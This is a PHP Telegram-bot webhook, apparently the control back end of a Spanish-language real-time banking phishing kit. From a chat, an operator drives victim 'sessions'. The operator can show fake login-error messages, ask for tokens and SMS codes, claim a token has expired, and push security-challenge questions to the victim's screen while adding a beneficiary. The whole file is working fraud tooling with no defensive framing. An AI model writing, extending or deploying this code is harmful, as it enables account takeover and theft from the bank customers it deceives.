<?php
require_once __DIR__ . '/config.php';

function ack_callback($callbackId, $text = '✅ Listo', $showAlert = false) {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => $text,
            'show_alert' => $showAlert,
        ]);
    }
}

$raw = @file_get_contents('php://input');
$update = json_decode(is_string($raw) ? $raw : '', true);
if (!is_array($update)) {
    http_response_code(200);
    echo 'OK';
    exit;
}

// 1) Cuando respondes al mensaje de pregunta o escribes la pregunta en el chat
if (!empty($update['message']) && is_array($update['message'])) {
    $msg = $update['message'];
    $text = isset($msg['text']) ? trim((string) $msg['text']) : '';
    $chatId = isset($msg['chat']['id']) ? (string) $msg['chat']['id'] : '';
    $replyToMsgId = isset($msg['reply_to_message']['message_id']) ? (int) $msg['reply_to_message']['message_id'] : 0;

    if ($text !== '' && strpos($text, '/') !== 0 && $chatId === (string) TELEGRAM_CHAT_ID) {
        $sessions = load_sessions();
        $targetId = '';
        $targetMode = 'agregar_bene';

        if ($replyToMsgId > 0) {
            foreach ($sessions as $sid => $sess) {
                $pendingMsgId = isset($sess['pending_question_msg_id']) ? (int) $sess['pending_question_msg_id'] : 0;
                if ($pendingMsgId === $replyToMsgId) {
                    $targetId = (string) $sid;
                    $targetMode = !empty($sess['pending_question_mode']) ? (string) $sess['pending_question_mode'] : 'agregar_bene';
                    break;
                }
            }
        }

        if ($targetId === '') {
            foreach ($sessions as $sid => $sess) {
                if (!empty($sess['pending_question_mode'])) {
                    $targetId = (string) $sid;
                    $targetMode = (string) $sess['pending_question_mode'];
                    break;
                }
            }
        }

        if ($targetId === '' && !empty($sessions)) {
            $latestTime = -1;
            foreach ($sessions as $sid => $sess) {
                $seen = isset($sess['last_seen']) ? (int) $sess['last_seen'] : 0;
                if ($seen >= $latestTime) {
                    $latestTime = $seen;
                    $targetId = (string) $sid;
                }
            }
        }

        if ($targetId !== '' && isset($sessions[$targetId])) {
            $s = &$sessions[$targetId];
            $s['bene_question'] = $text;
            $s['pending_question_mode'] = '';
            $s['pending_question_msg_id'] = 0;
            $s['command'] = ($targetMode === 'error_bene') ? 'error_bene' : 'agregar_bene';
            $s['status'] = $s['command'];
            $s['error_message'] = ($targetMode === 'error_bene')
                ? 'Verifique el código de seguridad y la respuesta a la pregunta desafío.'
                : '';
            $s['command_seq'] = (isset($s['command_seq']) ? (int) $s['command_seq'] : 0) + 1;
            $s['updated_at'] = date('Y-m-d H:i:s');
            $s['last_extra_line'] = '❓ Pregunta enviada: <b>' . htmlspecialchars($text, ENT_QUOTES, 'UTF-8') . '</b>';

            save_sessions($sessions);

            $updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
            sync_single_session_message($targetId, $s, $updatedMsg);
            save_sessions($sessions);

            telegram_request('sendMessage', [
                'chat_id' => TELEGRAM_CHAT_ID,
                'text' => "✅ Pregunta cargada en la pantalla para la sesión <code>{$targetId}</code>:\n<b>" . htmlspecialchars($text, ENT_QUOTES, 'UTF-8') . "</b>",
                'parse_mode' => 'HTML',
            ]);
        }
    }

    http_response_code(200);
    echo 'OK';
    exit;
}

if (empty($update['callback_query']) || !is_array($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = isset($cb['id']) ? (string) $cb['id'] : '';
$data = isset($cb['data']) ? (string) $cb['data'] : '';
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data);
$kind = isset($parts[0]) ? $parts[0] : '';

if (count($parts) !== 3 || $kind !== 'action') {
    ack_callback($callbackId, '⚠️ Acción no reconocida');
    echo 'OK';
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    ack_callback($callbackId, '❌ Sesión no encontrada', true);
    echo 'OK';
    exit;
}

$s = &$sessions[$sessionId];
if ($messageId !== null && $messageId > 0 && empty($s['telegram_message_id'])) {
    $s['telegram_message_id'] = $messageId;
}
$s['updated_at'] = date('Y-m-d H:i:s');

if ($action === 'agregar_bene' || $action === 'error_bene') {
    $s['pending_question_mode'] = $action;
    $s['last_extra_line'] = '✍️ Esperando que escribas la pregunta de desafío en Telegram...';
    save_sessions($sessions);
    ack_callback($callbackId, '✍️ Responde con la pregunta en el chat');

    $promptMsgId = send_challenge_prompt_message($sessionId, $action);
    $s['pending_question_msg_id'] = $promptMsgId;
    save_sessions($sessions);

    echo 'OK';
    exit;
}

$s['command_seq'] = (isset($s['command_seq']) ? (int) $s['command_seq'] : 0) + 1;
$feedbackText = '✅ Listo';
$statusLabel = '✅ Acción ejecutada';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'step1';
        $s['error_message'] = 'Las credenciales o datos ingresados no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'token':
        $s['command'] = 'token';
        $s['status'] = 'token';
        $s['error_message'] = '';
        $feedbackText = '🔑 Token solicitado';
        $statusLabel = '🔑 Token solicitado';
        break;

    case 'error_token':
        $s['command'] = 'error_token';
        $s['status'] = 'error_token';
        $s['error_message'] = 'El token que ingresó está vencido por favor vuelva a ingresar uno nuevo';
        $feedbackText = '🚫 Error token enviado';
        $statusLabel = '🚫 Error token enviado';
        break;

    case 'sms':
        $s['command'] = 'sms';
        $s['status'] = 'sms';
        $s['error_message'] = '';
        $feedbackText = '📩 SMS solicitado';
        $statusLabel = '📩 SMS solicitado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        $statusLabel = '⚠️ Acción inválida';
        break;
}

$s['last_extra_line'] = '📡 Última acción: <b>' . htmlspecialchars($statusLabel, ENT_QUOTES, 'UTF-8') . '</b>';
save_sessions($sessions);
ack_callback($callbackId, $feedbackText);

$updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
sync_single_session_message($sessionId, $s, $updatedMsg);
save_sessions($sessions);

echo 'OK';
